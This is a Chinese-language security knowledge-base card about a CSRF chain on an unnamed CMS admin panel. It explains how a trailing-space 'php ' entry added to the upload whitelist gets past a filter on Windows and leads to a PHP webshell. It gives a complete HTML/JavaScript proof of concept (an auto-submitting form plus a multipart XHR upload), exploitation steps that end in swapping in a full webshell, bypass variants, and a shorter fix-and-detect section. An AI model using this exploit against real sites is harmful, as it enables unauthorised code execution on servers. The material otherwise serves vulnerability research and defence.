---
id: web-generic-csrf-cms-upload-config-php-trailing-space-xhr-multipart-webshell
title: 某 CMS 后台 CSRF 组合链：上传白名单配置追加 php 尾随空格绕过 php 等值过滤（Windows 落盘去空格），再以 JS 手工 multipart XHR 上传 php.php 写 WebShell
type: scenario
domain: web
path: web/generic/csrf
technique: csrf-upload-config-trailing-space-xhr-multipart-webshell
tags:
- php
- csrf
- file-upload
- whitelist
- trailing-space
- windows
- multipart
- xhr
- webshell
- cms
- admin
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1529
  verified_at: '2026-12-22T11:55:16+08:00'
  notes: 已对照原文核对：typecheck 等值剔除 php 的代码、php 尾随空格配置绕过、Windows 落盘去空格、XHR 手工 multipart 上传 PoC 均与原文一致；原文未公开产品名，卡内保持匿名；原文外链图未下载，正文文字与代码片段可支撑结论。dedup 为 new，与既有 CSRF 写文件、改白名单卡非同一条利用链。
url: /docs/web/generic/csrf/web-generic-csrf-cms-upload-config-php-trailing-space-xhr-multipart-webshell/
draft: false
kb_aliases:
- CSRF 文件上传 getshell
- CSRF 改上传白名单
- php 尾随空格绕过上传过滤
- CSRF 修改上传类型配置
- XHR 手工 multipart CSRF 上传
- withCredentials CSRF 上传
- CSRF 组合拳上传木马
- 上传配置 CSRF 链
---

## 一句话结论

某 CMS 后台的「允许上传文件类型」配置保存接口与文件上传接口都没有 CSRF 防护：攻击者页面先自动提交表单把 `upfile_filetype` 追加 `php `（php 后带一个空格，绕过 `strtolower($x)=='php'` 的等值剔除；Windows 落盘自动去掉文件名尾部空格），再用 JS 手工拼 multipart 请求体、XHR `withCredentials=true` 跨域上传 `php.php `，已登录管理员访问页面后即被写入可执行的 PHP WebShell。

## 原理

- **配置即白名单**：上传校验 `typecheck($str_type, $uptype)` 把配置串 `upfile_filetype`（`zip|rar|doc|xls|...`）按 `|` 拆分，逐项 `strtolower` 后若等于 `php` 就 `continue` 丢弃，其余进白名单；上传文件的后缀 `$uptype` 经 `array_key_exists($uptype, $newallowType)` 命中即放行。
- **尾随空格绕过等值比较**：配置值写 `php `（尾部空格）→ `strtolower('php ')` 得 `"php "`，不等于 `"php"`，不会被过滤而进入白名单；上传文件名为 `php.php `，其后缀是带空格的 `php `，恰好命中白名单键。Windows 文件系统创建文件时自动忽略文件名末尾的空格 → 落盘为 `php.php`，PHP 正常解析。Linux 不剥离尾空格，落盘名带空格，不会按 PHP 执行。
- **为什么用 XHR 手工拼 multipart**：普通 HTML `<form enctype=multipart/form-data>` 的 `<input type=file>` 只能让受害者挑本地文件，攻击者无法用表单塞入自定义文件内容；于是用 JS 以字符串拼出完整 multipart 原始请求体（boundary、`Content-Disposition: form-data; name="upfilepath"; filename="php.php "`、文件内容），转成 `Uint8Array`→`Blob`，经 `XMLHttpRequest` 发送。`multipart/form-data` 属于 CORS 简单请求（不触发预检），设 `xhr.withCredentials = true` 即可让跨站 XHR 携带目标站 Cookie；响应能否读取受 CORS 限制，但 CSRF 不需要读响应。
- **两个动作的顺序**：同一个恶意页面里，先 `form.submit()` 提交配置修改（`archive=management&action=setsave`），紧接着 `submitRequest()` 发上传 XHR（`archive=filemanage&action=upfilesave`）；两步都借管理员的登录会话，均无 CSRF Token。
- **CSRF 前提**：管理员已登录后台并访问恶意页面；浏览器跨站请求携带 Cookie（老浏览器或会话 Cookie 未设 SameSite）。

## 触发条件

- 后台「上传类型」配置可通过 POST 修改且无 CSRF Token/来源校验；`typecheck` 只做 `== 'php'` 等值比较，未对值做 trim。
- 上传接口无 CSRF Token，接受 multipart，且与配置保存共用管理员会话。
- 目标为 Windows（落盘去文件名尾部空格）；Linux 需另有 trim 逻辑才成立。
- 管理员已登录并访问攻击者可控页面；跨站请求携带 Cookie。
- 上传目录在 Web 根内且 PHP 可执行，配置保存后即时生效。

## 利用步骤

1. 后台抓包：保存上传类型配置的请求（`POST /admin/index.php?archive=management&action=setsave`，参数 `upfile_pictype`、`uifile_movertype`、`upfile_filetype`）。
2. 抓包上传请求（`POST /admin/index.php?archive=filemanage&action=upfilesave`），记录 multipart 字段（`path`、`filetype`、`upfilepath` 等）。
3. 构造恶意 HTML：
   - 隐藏表单把 `upfile_filetype` 写成 `zip|rar|doc|xls|php |pdf`（`php` 后一个空格）；
   - JS 里拼 multipart 原始体：`filename="php.php "`（后缀带空格），内容 `<?php phpinfo(); ?>`；`xhr.open("POST", ".../upfilesave")`，`xhr.withCredentials = true`，`Content-Type: multipart/form-data; boundary=...`；
   - 页面加载时先 `form.submit()` 再 `submitRequest()`。
4. 把 HTML 放到攻击者站点，诱导已登录管理员访问。
5. 访问上传目录下的 `php.php` 验证（原文用 `phpinfo()` 作最小验证），再换完整 webshell。

## PoC

```html
<html><body>
<form action="http://TARGET/admin/index.php?archive=management&action=setsave" id="CSRF" method="post">
  <input type="hidden" name="upfile_pictype" value="jpg|png|gif">
  <input type="hidden" name="uifile_movertype" value="swf|mpg|flv|mp4">
  <input type="hidden" name="upfile_filetype" value="zip|rar|doc|xls|php |pdf">
</form>
<script>
function submitRequest() {
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "http://TARGET/admin/index.php?archive=filemanage&action=upfilesave", true);
  xhr.withCredentials = true;
  xhr.setRequestHeader("Content-Type", "multipart/form-data; boundary=---------------------------165693120326202");
  var body = "-----------------------------165693120326202\r\n" +
    "Content-Disposition: form-data; name=\"path\"\r\n\r\n" +
    "upfile/\r\n" +
    "-----------------------------165693120326202\r\n" +
    "Content-Disposition: form-data; name=\"filetype\"\r\n\r\n" +
    "file\r\n" +
    "-----------------------------165693120326202\r\n" +
    "Content-Disposition: form-data; name=\"upfilepath\"; filename=\"php.php \"\r\n" +
    "Content-Type: application/octet-stream\r\n\r\n" +
    "<?php phpinfo(); ?>\r\n" +
    "-----------------------------165693120326202--\r\n";
  var aBody = new Uint8Array(body.length);
  for (var i = 0; i < aBody.length; i++) aBody[i] = body.charCodeAt(i);
  xhr.send(new Blob([aBody]));
}
document.getElementById("CSRF").submit();
submitRequest();
</script>
</body></html>
```

说明：原 PoC 的 multipart 体还带 `MAX_FILE_SIZE`、`img_width`、`img_height`、`lng`、`isgetback` 等表单字段，按目标实际表单补齐即可；`upfile_filetype` 里 `php` 后面的空格与 `filename` 末尾的空格是绕过关键，不能丢。

## 变体与关联

- **绕过变体**：`php `（尾随空格）、`php\t`、`pHp `（strtolower 后仍是 `php `）；若代码做了 trim 但没去尾点，可用 `php.`（Windows 去尾点，见 [[web-generic-file-upload-blacklist-trailing-dot-windows-php]]）；后缀等值比较失配类技巧见 [[web-generic-file-upload-extension-blacklist-trailing-space]]、[[web-generic-file-upload-save-name-pathinfo-trailing-space]]、[[web-generic-file-upload-fckeditor-connector-trailing-space-php]]。
- **同主题关联**：[[web-generic-file-upload-admin-upload-type-setting-append-php]]（已拿后台后直接改白名单加 `php`）；本卡是借 CSRF 改配置（无后台会话），且需 `php ` 绕过服务端对 `php` 的剔除，并用 XHR 手工 multipart 上传。
- **CSRF 关联**：[[web-generic-csrf-missing-token-state-changing-endpoint]]（无 Token 自动提交表单）、[[web-generic-csrf-dedecms-file-manager-write-webshell]]（CSRF 直接写文件）、[[web-generic-csrf-ofcms-template-save-arbitrary-file-write]]、[[web-generic-csrf-ecommerce-admin-remote-image-fetch-upload-htaccess-webshell]]（借 remote_image 抓取写文件）。
- **边界**：Linux 服务器不剥离尾空格 → 落地为 `php.php ` 不解析；配置保存接口有 Token 或需二次验证时失效；上传目录不可执行脚本时只能上传不可执行文件；管理员未登录/会话失效或浏览器 SameSite 拦截跨站 Cookie 时不成立。

## 检测与防御

- **修复**：配置保存与上传接口加 CSRF Token 并校验 Origin/Referer；会话 Cookie 设 `SameSite=Lax/Strict`。
- **校验加固**：`typecheck` 对白名单项与上传后缀都先 `trim()` + `strtolower()` 再比较，归一化后等于 `php`/`phtml`/`php5` 等脚本后缀一律拒绝；服务端硬编码禁止脚本类型，不把白名单做成可配。
- **文件名规范化**：保存前对文件名做规范化（去尾空格/尾点），拒绝含尾随空白或点的文件名。
- **检测**：配置保存请求 `upfile_filetype` 出现 `php ` 等带空白项；multipart 上传的 `filename` 带尾随空格；跨站 Referer 的后台 POST；上传目录出现新 PHP 文件。
